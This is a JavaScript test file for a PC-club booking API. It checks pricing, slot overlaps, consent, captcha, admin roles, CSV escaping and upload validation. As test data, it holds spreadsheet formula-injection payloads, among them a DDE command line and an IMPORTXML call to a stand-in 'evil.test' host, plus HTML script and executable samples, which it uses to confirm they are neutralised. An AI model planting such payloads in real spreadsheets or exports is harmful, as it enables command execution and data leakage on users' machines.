import test from "node:test";
import assert from "node:assert/strict";

import { derivePcToken, resetAuthRateLimitForTests } from "../functions/_lib/auth.js";
import {
  calculateBookingPrice,
  escapeSpreadsheetCell,
  bookingsToCsv,
  validateXlsxBuffer,
  verifyTurnstile,
} from "../functions/_lib/booking.js";
import * as bookFn from "../functions/api/book.js";
import * as adminBookingsFn from "../functions/api/admin/bookings.js";

function createBookingMockDb(options = {}) {
  const bookings = new Map();
  const audit = [];

  function makeStmt(sql) {
    let params = [];
    const stmt = {
      _isSelect: sql.trim().toUpperCase().startsWith("SELECT"),
      bind(...args) {
        params = args;
        return stmt;
      },
      async run() {
        if (options.failOnQuery) {
          throw new Error("D1_INTERNAL_SECRET_TABLE_ERROR");
        }
        const s = sql.trim();
        if (s.startsWith("CREATE TABLE") || s.startsWith("CREATE INDEX")) {
          return { success: true, meta: { changes: 0 } };
        }
        if (s.startsWith("INSERT INTO bookings")) {
          const [
            id,
            pcId,
            zone,
            startTs,
            endTs,
            durationMin,
            pricePln,
            customerName,
            contact,
            gdprConsentTs,
            ipHash,
            createdAt,
            updatedAt,
          ] = params;

          // Перевірка перетину [start_ts, end_ts) для активних статусів ('confirmed', 'pending')
          for (const existing of bookings.values()) {
            if (
              existing.pc_id === pcId &&
              (existing.status === "confirmed" || existing.status === "pending") &&
              existing.start_ts < endTs &&
              existing.end_ts > startTs
            ) {
              return { success: true, meta: { changes: 0 } };
            }
          }

          bookings.set(id, {
            id,
            pc_id: pcId,
            zone,
            start_ts: startTs,
            end_ts: endTs,
            duration_min: durationMin,
            price_pln: pricePln,
            status: "confirmed",
            customer_name: customerName,
            contact,
            gdpr_consent: 1,
            gdpr_consent_ts: gdprConsentTs,
            client_ip_hash: ipHash,
            created_at: createdAt,
            updated_at: updatedAt,
          });
          return { success: true, meta: { changes: 1 } };
        }
        if (s.startsWith("INSERT INTO booking_audit")) {
          if (s.includes("'created'")) {
            audit.push({
              id: audit.length + 1,
              booking_id: params[0],
              action: "created",
              actor: "public",
              meta_json: params[1],
              created_at: params[2],
            });
          } else if (s.includes("'export_csv'")) {
            audit.push({
              id: audit.length + 1,
              booking_id: "*",
              action: "export_csv",
              actor: "admin",
              meta_json: params[0],
              created_at: params[1],
            });
          } else if (s.includes("'cancelled'")) {
            audit.push({
              id: audit.length + 1,
              booking_id: params[0],
              action: "cancelled",
              actor: "admin",
              meta_json: params[1],
              created_at: params[2],
            });
          } else {
            throw new Error(`Unexpected audit INSERT SQL in mock DB: ${s}`);
          }
          return { success: true, meta: { changes: 1 } };
        }
        if (s.startsWith("UPDATE bookings SET status = 'cancelled'")) {
          const [updatedAt, id] = params;
          const row = bookings.get(id);
          if (!row) return { success: true, meta: { changes: 0 } };
          row.status = "cancelled";
          row.updated_at = updatedAt;
          return { success: true, meta: { changes: 1 } };
        }
        throw new Error(`Unexpected run SQL in mock DB: ${s}`);
      },
      async all() {
        if (options.failOnQuery) {
          throw new Error("D1_INTERNAL_SECRET_TABLE_ERROR");
        }
        const s = sql.trim();
        if (s.startsWith("SELECT id, status FROM bookings WHERE id = ?1")) {
          const row = bookings.get(params[0]);
          return { results: row ? [{ id: row.id, status: row.status }] : [] };
        }
        if (s.startsWith("SELECT id, pc_id, zone, start_ts")) {
          let rows = Array.from(bookings.values());
          let idx = 0;
          if (s.includes("status = ?")) {
            const st = params[idx++];
            rows = rows.filter((r) => r.status === st);
          }
          if (s.includes("pc_id = ?")) {
            const pc = params[idx++];
            rows = rows.filter((r) => r.pc_id === pc);
          }
          const limit = params[idx] ?? 200;
          rows.sort((a, b) => b.start_ts - a.start_ts || b.created_at - a.created_at);
          return { results: rows.slice(0, limit).map((r) => ({ ...r })) };
        }
        throw new Error(`Unexpected all SQL in mock DB: ${s}`);
      },
      async first() {
        const res = await stmt.all();
        return res.results?.[0] ?? null;
      },
    };
    return stmt;
  }

  return {
    _bookings: bookings,
    _audit: audit,
    prepare(sql) {
      return makeStmt(sql);
    },
    async batch(stmts) {
      const out = [];
      for (const s of stmts) {
        out.push(s._isSelect ? await s.all() : await s.run());
      }
      return out;
    },
  };
}

function makeTurnstileFetch(success = true, ok = true) {
  return async () => ({
    ok,
    async json() {
      return { success };
    },
  });
}

function futureSlotTs(offsetSec = 3600) {
  return Math.floor(Date.now() / 1000) + offsetSec;
}

function makeBookRequest(body, ip = "203.0.113.10") {
  return new Request("https://vade.example/api/book", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "CF-Connecting-IP": ip,
    },
    body: JSON.stringify(body),
  });
}

function baseEnv(db, overrides = {}) {
  return {
    DB: db,
    BOOKING_ENABLED: "true",
    TURNSTILE_SECRET_KEY: "test-turnstile-secret",
    TURNSTILE_FETCH: makeTurnstileFetch(true, true),
    ADMIN_TOKEN: "admin-secret-token-123",
    VADE_TOKEN: "vade-secret-token-456",
    BOOKING_ADMIN_TOKEN: "booking-admin-secret-789",
    AGENT_TOKEN: "agent-secret-token-000",
    AGENT_MASTER: "master-hmac-secret",
    ...overrides,
  };
}

test("POST /api/book returns 503 when BOOKING_ENABLED !== 'true'", async () => {
  const db = createBookingMockDb({ failOnQuery: true });
  const req = makeBookRequest({ pcId: "pc-1" });

  const res = await bookFn.onRequestPost({
    request: req,
    env: baseEnv(db, { BOOKING_ENABLED: "false" }),
  });

  assert.equal(res.status, 503);
  assert.equal(res.headers.get("Cache-Control"), "no-store");
  const json = await res.json();
  assert.equal(json.ok, false);
  assert.equal(json.code, "booking_disabled");
  assert.ok(json.requestId);
});

test("POST /api/book ignores client-supplied price and computes server tariff", async () => {
  const db = createBookingMockDb();
  const startTs = futureSlotTs(7200);
  const expected = calculateBookingPrice("standard", 120, startTs);
  assert.equal(expected.ok, true);

  const res = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-5",
      zone: "standard",
      startTs,
      durationMinutes: 120,
      customerName: "Olena Koval",
      contact: "+48 515 588 475",
      gdprConsent: true,
      turnstileToken: "valid-token",
      price: 0,
      totalPricePln: 1,
      hourlyRatePln: 0,
    }),
    env: baseEnv(db),
  });

  assert.equal(res.status, 201);
  assert.equal(res.headers.get("Cache-Control"), "no-store");
  const body = await res.json();
  assert.equal(body.ok, true);
  assert.equal(body.booking.totalPricePln, expected.totalPricePln);
  assert.notEqual(body.booking.totalPricePln, 0);
  assert.notEqual(body.booking.totalPricePln, 1);
  assert.equal(db._bookings.size, 1);
  assert.equal(db._audit.length, 1);
  assert.equal(db._audit[0].action, "created");
});

test("POST /api/book prevents double-booking overlap (409) and allows adjacent slots", async () => {
  const db = createBookingMockDb();
  const startTs = futureSlotTs(10800);
  const env = baseEnv(db);

  // 1) Перше бронювання [startTs, startTs + 7200)
  const first = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-18",
      zone: "streamer",
      startTs,
      durationMinutes: 120,
      customerName: "Taras Shevchenko",
      contact: "@taras_gg",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(first.status, 201);

  // 2) Перетин: початок через 1 годину після першого
  const overlap = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-18",
      zone: "streamer",
      startTs: startTs + 3600,
      durationMinutes: 60,
      customerName: "Andrii Melnyk",
      contact: "andrii@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(overlap.status, 409);
  assert.equal((await overlap.json()).code, "slot_conflict");

  // 3) Встик [startTs + 7200, startTs + 10800) дозволяється
  const adjacent = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-18",
      zone: "streamer",
      startTs: startTs + 7200,
      durationMinutes: 60,
      customerName: "Andrii Melnyk",
      contact: "andrii@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(adjacent.status, 201);
});

test("POST /api/book rejects missing or non-boolean gdprConsent (400)", async () => {
  const db = createBookingMockDb();
  const startTs = futureSlotTs(3600);
  const env = baseEnv(db);

  for (const gdprConsent of [undefined, false, "true", 1]) {
    const res = await bookFn.onRequestPost({
      request: makeBookRequest({
        pcId: "pc-2",
        zone: "standard",
        startTs,
        durationMinutes: 60,
        customerName: "Jan Nowak",
        contact: "jan@example.com",
        gdprConsent,
        turnstileToken: "valid-token",
      }),
      env,
    });
    assert.equal(res.status, 400);
    const json = await res.json();
    assert.equal(json.code, "gdpr_required");
  }
  assert.equal(db._bookings.size, 0);
});

test("Turnstile verification is fail-closed", async () => {
  // Немає секрету
  const noSecret = await verifyTurnstile("tok", "1.2.3.4", {}, makeTurnstileFetch(true, true));
  assert.equal(noSecret.ok, false);

  // Немає токена
  const noToken = await verifyTurnstile("", "1.2.3.4", { TURNSTILE_SECRET_KEY: "sec" }, makeTurnstileFetch(true, true));
  assert.equal(noToken.ok, false);

  // Невалідний токен від Cloudflare
  const failed = await verifyTurnstile("bad", "1.2.3.4", { TURNSTILE_SECRET_KEY: "sec" }, makeTurnstileFetch(false, true));
  assert.equal(failed.ok, false);

  // Мережева помилка
  const netErr = await verifyTurnstile(
    "tok",
    "1.2.3.4",
    { TURNSTILE_SECRET_KEY: "sec" },
    async () => {
      throw new Error("network down");
    }
  );
  assert.equal(netErr.ok, false);

  // Перевірка через POST /api/book без секрету
  const db = createBookingMockDb();
  const res = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-3",
      zone: "standard",
      startTs: futureSlotTs(3600),
      durationMinutes: 60,
      customerName: "Piotr Kowalski",
      contact: "+48500100200",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env: baseEnv(db, { TURNSTILE_SECRET_KEY: "" }),
  });
  assert.equal(res.status, 503);
  assert.equal(db._bookings.size, 0);
});

test("Admin /api/admin/bookings enforces role separation and supports GET/CSV/DELETE", async () => {
  resetAuthRateLimitForTests();
  const db = createBookingMockDb();
  const env = baseEnv(db);
  const startTs = futureSlotTs(7200);

  // Створюємо бронювання з потенційно небезпечним формульним іменем (імітація запису для тесту експорту)
  await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-7",
      zone: "standard",
      startTs,
      durationMinutes: 60,
      customerName: "=CMD|'/C calc'!A0",
      contact: "+48515588475",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });

  const createdId = Array.from(db._bookings.keys())[0];
  assert.ok(createdId);

  // Анонімний запит -> 401
  const anonGet = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings"),
    env,
  });
  assert.equal(anonGet.status, 401);

  // AGENT_TOKEN -> 403
  const agentGet = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings", {
      headers: { Authorization: `Bearer ${env.AGENT_TOKEN}` },
    }),
    env,
  });
  assert.equal(agentGet.status, 403);

  // Per-PC HMAC токен -> 401
  const pcToken = await derivePcToken(env.AGENT_MASTER, "pc-7");
  const pcDel = await adminBookingsFn.onRequestDelete({
    request: new Request(`https://vade.example/api/admin/bookings?id=${createdId}`, {
      method: "DELETE",
      headers: { Authorization: `Bearer ${pcToken}` },
    }),
    env,
  });
  assert.equal(pcDel.status, 401);

  // ADMIN_TOKEN GET JSON -> 200
  const adminGet = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings", {
      headers: { Authorization: `Bearer ${env.ADMIN_TOKEN}` },
    }),
    env,
  });
  assert.equal(adminGet.status, 200);
  assert.equal(adminGet.headers.get("Cache-Control"), "no-store");
  const listJson = await adminGet.json();
  assert.equal(listJson.bookings.length, 1);

  // BOOKING_ADMIN_TOKEN GET CSV -> 200 + безпечні заголовки + формульний захист + аудит
  const csvRes = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings?format=csv", {
      headers: { Authorization: `Bearer ${env.BOOKING_ADMIN_TOKEN}` },
    }),
    env,
  });
  assert.equal(csvRes.status, 200);
  assert.equal(csvRes.headers.get("Content-Type"), "text/csv; charset=utf-8");
  assert.equal(csvRes.headers.get("Content-Disposition"), 'attachment; filename="vade-bookings.csv"');
  assert.equal(csvRes.headers.get("X-Content-Type-Options"), "nosniff");
  assert.equal(csvRes.headers.get("Cache-Control"), "no-store");
  const csvText = await csvRes.text();
  assert.ok(csvText.includes("'=CMD|'/C calc'!A0"));
  assert.ok(db._audit.some((a) => a.action === "export_csv"));

  // VADE_TOKEN DELETE -> 200 і скасування звільняє слот
  const delRes = await adminBookingsFn.onRequestDelete({
    request: new Request(`https://vade.example/api/admin/bookings?id=${createdId}`, {
      method: "DELETE",
      headers: { Authorization: `Bearer ${env.VADE_TOKEN}` },
    }),
    env,
  });
  assert.equal(delRes.status, 200);
  assert.equal(delRes.headers.get("Cache-Control"), "no-store");
  assert.equal(db._bookings.get(createdId).status, "cancelled");
  assert.ok(db._audit.some((a) => a.action === "cancelled" && a.booking_id === createdId));

  // Повторне бронювання того ж слоту після скасування успішне (201)
  const rebook = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-7",
      zone: "standard",
      startTs,
      durationMinutes: 60,
      customerName: "Maria Ivanova",
      contact: "maria@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(rebook.status, 201);
});

test("escapeSpreadsheetCell and bookingsToCsv neutralize formula injection payloads", () => {
  const payloads = [
    ["=CMD|'/C calc'!A0", "'=CMD|'/C calc'!A0"],
    ["+SUM(A1:A2)", "'+SUM(A1:A2)"],
    ["-1+1", "'-1+1"],
    ["@IMPORTXML(\"https://evil.test\",\"//a\")", "'@IMPORTXML(\"https://evil.test\",\"//a\")"],
    ["\t=1+1", "'\t=1+1"],
    ["\r=1+1", "'\r=1+1"],
    ["\n=1+1", "'\n=1+1"],
    ["   =2+2", "'   =2+2"],
    ["Normal Player", "Normal Player"],
    ["14", "14"],
  ];

  for (const [input, expected] of payloads) {
    assert.equal(escapeSpreadsheetCell(input), expected);
  }

  const csv = bookingsToCsv([
    {
      id: "bk-1",
      pc_id: "pc-1",
      zone: "standard",
      start_ts: 1700000000,
      end_ts: 1700003600,
      duration_min: 60,
      price_pln: 7,
      status: "confirmed",
      customer_name: "+SUM(1,2)",
      contact: "@IMPORTXML",
      gdpr_consent: 1,
      created_at: 1700000000,
    },
  ]);

  assert.ok(csv.includes("'+SUM(1,2)"));
  assert.ok(csv.includes("'@IMPORTXML"));
  assert.ok(csv.endsWith("\r\n"));
});

test("validateXlsxBuffer accepts valid OpenXML ZIP and rejects OLE2 / HTML / EXE / xlsm macros", () => {
  const enc = new TextEncoder();

  // Валідний мінімальний ZIP-буфер з magic bytes 50 4B 03 04 та необхідними XML-маркерами
  const validHeader = new Uint8Array([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00]);
  const validEntries = enc.encode("[Content_Types].xml\0xl/workbook.xml\0xl/worksheets/sheet1.xml");
  const validXlsx = new Uint8Array(validHeader.length + validEntries.length);
  validXlsx.set(validHeader, 0);
  validXlsx.set(validEntries, validHeader.length);
  assert.equal(validateXlsxBuffer(validXlsx).ok, true);

  // .xlsm із vbaProject.bin відхиляється
  const macroPayload = enc.encode("[Content_Types].xml\0xl/workbook.xml\0xl/vbaProject.bin");
  const xlsm = new Uint8Array(validHeader.length + macroPayload.length);
  xlsm.set(validHeader, 0);
  xlsm.set(macroPayload, validHeader.length);
  const macroRes = validateXlsxBuffer(xlsm);
  assert.equal(macroRes.ok, false);
  assert.equal(macroRes.code, "macros_rejected");

  // OLE2 (.xls) D0 CF 11 E0 відхиляється
  const ole2 = new Uint8Array(64);
  ole2.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0);
  const oleRes = validateXlsxBuffer(ole2);
  assert.equal(oleRes.ok, false);
  assert.equal(oleRes.code, "ole2_rejected");

  // HTML payload відхиляється
  const html = enc.encode("<!DOCTYPE html><html><body><script>alert(1)</script></body></html>");
  assert.equal(validateXlsxBuffer(html).ok, false);

  // EXE (MZ) payload відхиляється
  const exe = new Uint8Array(64);
  exe.set([0x4d, 0x5a, 0x90, 0x00], 0);
  assert.equal(validateXlsxBuffer(exe).code, "executable_rejected");

  // ZIP без xl/workbook.xml відхиляється
  const plainZip = new Uint8Array(validHeader.length + 32);
  plainZip.set(validHeader, 0);
  plainZip.set(enc.encode("random.txt"), validHeader.length);
  assert.equal(validateXlsxBuffer(plainZip).code, "missing_xlsx_entries");
});

test("D1 failures do not leak internal database details in responses", async () => {
  const failingDb = createBookingMockDb({ failOnQuery: true });
  const env = baseEnv(failingDb);

  const bookRes = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-1",
      zone: "standard",
      startTs: futureSlotTs(3600),
      durationMinutes: 60,
      customerName: "Test User",
      contact: "test@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(bookRes.status, 503);
  const bookText = await bookRes.text();
  assert.equal(bookText.includes("D1_INTERNAL_SECRET_TABLE_ERROR"), false);

  const adminRes = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings", {
      headers: { Authorization: `Bearer ${env.ADMIN_TOKEN}` },
    }),
    env,
  });
  assert.equal(adminRes.status, 503);
  const adminText = await adminRes.text();
  assert.equal(adminText.includes("D1_INTERNAL_SECRET_TABLE_ERROR"), false);
});
